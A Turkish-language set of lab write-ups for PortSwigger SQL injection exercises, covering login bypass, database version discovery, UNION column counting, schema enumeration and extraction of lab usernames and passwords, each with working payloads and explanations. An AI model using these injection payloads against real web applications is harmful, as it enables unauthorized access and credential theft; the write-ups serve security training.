Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data
Zorluk: Kolay - https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data

Hedef: Piyasaya sürülmemiş ürünleri listelemek.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor.
Orijinal sorgu: SELECT * FROM products WHERE category = 'Gifts' AND released = 1

Payload:
GET /filter?category='+OR+1=1--

Açıklama:
- ' → category='' stringini kapatıp OR 1=1'i gerçek SQL koduna çeviriyor.
- -- → geri kalan sorguyu (kapanmamış tırnak + AND released=1 filtresi) yorum satırına alıp devre dışı bırakıyor.
- Sonuç sorgu: SELECT * FROM products WHERE category='' OR 1=1
- 1=1 her satır için true olduğundan released=0 olan (yayınlanmamış) ürünler de dahil tüm ürünler listeleniyor.

Alternatif payloadlar: ' OR '1'='1  |  ' OR 1=1#  |  ' OR 1=1/*

Sonuç: Çözüldü ✅

---

Lab: SQL injection vulnerability allowing login bypass
Zorluk: Kolay - https://portswigger.net/web-security/sql-injection/lab-login-bypass

Hedef: Şifre bilmeden administrator olarak login olmak.

Zaafiyet: Login sorgusu muhtemelen şu şekilde:
SELECT * FROM users WHERE username = 'x' AND password = 'y'
Önce tırnak (') denendi → syntax error döndü, injection'ın işareti.

Payload:
Username: administrator'--
Password: (herhangi bir şey)

Açıklama:
- ' → username='' stringini kapatıyor.
- -- → geri kalan sorguyu (AND password='...') yorum satırına alıp siliyor.
- Sonuç sorgu: SELECT * FROM users WHERE username='administrator'
- Password kontrolü hiç çalışmıyor, administrator olarak login oluyor.

Sonuç: Çözüldü ✅

---

Lab: SQL injection attack, querying the database type and version on Oracle
Zorluk: Kolay - https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle

Hedef: Oracle veritabanının tipini ve versiyonunu sorguyla öğrenmek.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection).

Payload:
GET /filter?category=Accessories'UNION SELECT banner, NULL FROM v$version--

Açıklama:
- ' → category string'ini kapatıyor (ilk denemede bu tırnak eksikti, sorgu syntax olarak bozuk kalıp 500 dönüyordu).
- UNION SELECT, orijinal sorgunun sonucuna ikinci bir sorgunun sonucunu ekliyor; sütun sayısı orijinal sorguyla birebir eşleşmeli — burada 2 sütun gerekiyordu.
- Oracle'da FROM'suz SELECT yazılamaz (MySQL'deki SELECT @@version gibi olmuyor), bu yüzden bir tablo/view gerekiyor.
- v$version → Oracle'ın versiyon bilgisini tutan sistem view'ı, banner sütunu bu bilgiyi taşıyor.
- NULL → 2. sütunu tip uyuşmazlığı yaratmadan doldurmak için kullanılan placeholder.
- -- → geri kalan sorguyu susturuyor.
- Sonuç: sayfada ürün adı yerine Oracle versiyon banner'ı görüntüleniyor.

---

Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft
Zorluk: Kolay - https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft

Hedef: Veritabanı versiyon string'ini görüntülemek.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection).

Payload:
GET /filter?category=Gifts' UNION SELECT @@version, 'deneme'#

Açıklama:
- ' → category string'ini kapatıyor.
- @@version → MySQL ve Microsoft SQL Server'a özgü sistem değişkeni, DB versiyon bilgisini doğrudan döndürüyor (Oracle'daki gibi FROM'lu bir view'a gerek yok — bu labın Oracle'dan farkı).
- 'deneme' → 2. sütunu doldurmak için placeholder (2 sütun bekleniyor).
- # → MySQL'de tek satır yorum karakteri, -- alternatifi 
- Sonuç: sayfada ürün adı yerine DB versiyon bilgisi görüntüleniyor.

Sonuç: Çözüldü ✅

---

Lab: SQL injection attack, listing the database contents on non-Oracle databases
Zorluk: Orta - https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

Hedef: users tablosundan administrator şifresini çekip login olmak.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection). Non-Oracle olduğu için tablo/sütun keşfi information_schema üzerinden yapılıyor. Önce tek tırnak (') denendi → 500 döndü, injection'ın varlığı.

Payload:
1) Sütun sayısı: category=Pets' UNION SELECT NULL,NULL--   -> 2 sütun geldi
2) Text kontrolü: category=Pets' UNION SELECT 'a','a'--   -> ikisi de text olduğu test edildi
3) Tablolar: category=Pets' UNION SELECT table_name,NULL FROM information_schema.tables--   -> users_vaxbpj
4) Sütunlar: category=Pets' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_vaxbpj'--   -> username_rfejqo, password_lnuotc
5) Veri: category=Pets' UNION SELECT username_rfejqo,password_lnuotc FROM users_vaxbpj--   -> administrator / 8gownbhabyymy2osrzh7

Açıklama:
- ' → category string'ini kapatıyor, UNION SELECT ikinci sorguyu ekliyor; sütun sayısı orijinal sorguyla eşleşmeli, NULL,NULL ile 2 olduğu bulundu.
- 'a','a' → iki sütunun da text tuttuğunu gösteriyor, veri string olarak basılabiliyor.
- information_schema.tables → DB'deki tüm tabloları tutan sistem view'ı; buradan users_vaxbpj tablosu bulundu (Oracle'da all_tables olurdu — non-Oracle farkı).
- information_schema.columns + WHERE table_name='users_vaxbpj' → o tablonun sütun isimlerini döndürüyor: username_rfejqo, password_lnuotc.
- -- → kalan sorguyu susturuyor.
- Son sorgu username ve password sütununu yan yana basıyor; administrator satırındaki plaintext şifreyle login olunuyor.

Sonuç: Çözüldü ✅

Lab: SQL injection attack, listing the database contents on Oracle
Zorluk: Orta - https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle

Hedef: users tablosundan administrator şifresini çekip login olmak.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection). Oracle olduğu için tablo/sütun keşfi all_tables ve all_tab_columns üzerinden yapılıyor. Önce tek tırnak (') denendi → 500 döndü, injection ihtimali yükseldi.

Payload:
1) Sütun sayısı: category=Pets' UNION SELECT NULL,NULL FROM dual--   -> 2 sütun
2) Text kontrolü: category=Pets' UNION SELECT 'a','lphunter' FROM dual--   -> ikisi de text
3) Tablolar: category=Pets' UNION SELECT table_name,NULL FROM all_tables--   -> USERS_RQREYQ
4) Sütunlar: category=Pets' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_RQREYQ'--   -> USERNAME_DXBDLE, PASSWORD_QRHTVJ
5) Veri: category=Pets' UNION SELECT USERNAME_DXBDLE,PASSWORD_QRHTVJ FROM USERS_RQREYQ--   -> administrator / *****************

Açıklama:
- ' → category string'ini kapatıyor, UNION SELECT ikinci sorguyu ekliyor; Oracle'da FROM zorunlu olduğu için FROM dual eklendi, NULL,NULL ile 2 sütun olduğu bulundu.
- 'a','a' → iki sütunun da text tuttuğunu gösteriyor, veri string olarak basılabiliyor.
- all_tables → Oracle'ın tüm tabloları tutan sistem view'ı (non-Oracle'daki information_schema.tables karşılığı); buradan USERS_RQREYQ bulundu.
- all_tab_columns + WHERE table_name='USERS_RQREYQ' → o tablonun sütun isimlerini döndürüyor: USERNAME_DXBDLE, PASSWORD_QRHTVJ. Oracle katalogda isimleri büyük harf tuttuğu için tablo adı tırnak içinde ve BÜYÜK yazılmalı.
- -- → kalan sorguyu susturuyor.
- Son sorgu username ve password sütununu yan yana basıyor; administrator satırındaki plaintext şifreyle login olunuyor.

Sonuç: Çözüldü ✅

Lab: SQL injection UNION attack, determining the number of columns returned by the query
Zorluk: Orta - https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns

Hedef: UNION saldırısı için orijinal sorgunun kaç sütun döndürdüğünü bulmak.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection).

Payload:
1) ORDER BY ile yoklama: category=Pets' ORDER BY 1--  2--  3--  4--   -> 4'te 500 patladı, demek 3 sütun
2) UNION ile teyit: category=Pets' UNION SELECT NULL,NULL,NULL--   -> 200, lab çözüldü

Açıklama:
- ORDER BY N → sonucu N'inci sütuna göre sıralar; o sütun yoksa sorgu patlar. İlk hata aldığın sayının bir eksiği sütun sayısıdır (4'te patladı → 3 sütun).
- UNION'da iki sorgunun sütun sayısı birebir eşleşmezse sorgu patlar; NULL her veri tipine uyduğu için tip çakışması olmadan sadece sütun sayısını yoklamaya yarar.
- Doğru sayıda NULL (3) verilince 200 döndü, UNION oturdu — sütun sayısı teyit edildi.
- -- → kalan sorguyu susturuyor.

Sonuç: Çözüldü ✅

Lab: SQL injection UNION attack, finding a column containing text
Zorluk: Orta - https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text

Hedef: String veri tutan sütunu bulmak ve lab'ın verdiği random değeri sonuç satırında göstermek.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection).

Payload:
1) Sütun sayısı: category=...' ORDER BY 1--  2--  3--  4--   -> 4'te 500, 3 sütun
2) Text sütun arama: category=...' UNION SELECT 'lphunter',NULL,NULL--  /  NULL,'lphunter',NULL--  /  NULL,NULL,'lphunter'--   -> 2. sütun 200 döndü ve lphunter bastı
3) Random değeri bastırma: category=...' UNION SELECT NULL,'<lab-random-degeri>',NULL--   -> değer sayfada göründü, lab çözüldü

Açıklama:
- Sütun sayısı ORDER BY ile 3 bulundu.
- Her sütuna tek tek string konup diğerleri NULL bırakıldı. String kabul etmeyen (sayısal/tarih) sütun tip çakışmasından 500 verir; text tutan sütun 200 döner ve değeri ekrana basar. Burada 2. sütun text.
- NULL, aranmayan sütunları tip derdi olmadan doldurmaya yarıyor.
- Text sütun bulununca 'lphunter' yerine lab'ın verdiği random değer yazıldı ve sonuç satırında gösterilerek lab çözüldü.
- -- → kalan sorguyu susturuyor.

Sonuç: Çözüldü ✅

Lab: SQL injection UNION attack, retrieving data from other tables
Zorluk: Orta - https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables

Hedef: users tablosundaki tüm username/password'leri çekip administrator olarak login olmak.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection). Tablo ve sütun isimleri bu lab'da hazır veriliyor (users / username, password), schema keşfine gerek yok.

Payload:
1) Sütun sayısı: category=...' UNION SELECT NULL,NULL--   -> 2 sütun
2) Veri: category=...' UNION SELECT username,password FROM users--   -> tüm kullanıcılar satır satır döküldü, administrator alındı

Açıklama:
- 2 sütun var, ikisi de text; tablo/sütun hazır verildiği için direkt users'tan çekildi (all_tables/information_schema'ya gerek yok).
- FROM users tüm satırları döndürür; her kullanıcı ürünlerin altına ayrı bir satır olarak basılır — tek satır değil, aşağı kaydırınca hepsi görünür.
- administrator satırındaki plaintext şifreyle login olundu.
- -- → kalan sorguyu susturuyor.

Sonuç: Çözüldü ✅

Lab: SQL injection UNION attack, retrieving multiple values in a single column
Zorluk: Orta - https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column

Hedef: users tablosundaki username/password'leri çekip administrator olarak login olmak.

Zaafiyet: category parametresi filtrelenmeden sorguya ekleniyor (UNION-based injection). Bu lab'da 2 sütun var ama sadece biri text kabul ediyor; iki veri tek sütuna birleştirilerek (concatenation) çekiliyor.

Payload:
1) Sütun sayısı: category=...' UNION SELECT NULL,NULL--   -> 2 sütun
2) Text sütun arama: category=...' UNION SELECT 'lphunter',NULL--  /  NULL,'lphunter'--   -> sadece 2. sütun text
3) Veri: category=...' UNION SELECT NULL, username||'~'||password FROM users--   -> tüm kullanıcılar tek sütunda, administrator alındı

Açıklama:
- 2 sütun var ama sadece 2. sütun text; ilkine string koyulunca tip çakışmasından patlar.
- Tek text sütun olduğu için username ve password || ile birleştirilip tek hücrede basıldı. '~' ayraç sayesinde hangisi username hangisi password ayırt ediliyor (administrator~sifre gibi gelir).
- || Oracle/PostgreSQL'de string birleştirme operatörü; MySQL'de bunun yerine CONCAT(username,'~',password) kullanılır.
- NULL, text olmayan sütunu dolduruyor.
- administrator satırındaki plaintext şifreyle login olundu.
- -- → kalan sorguyu susturuyor.

Sonuç: Çözüldü ✅
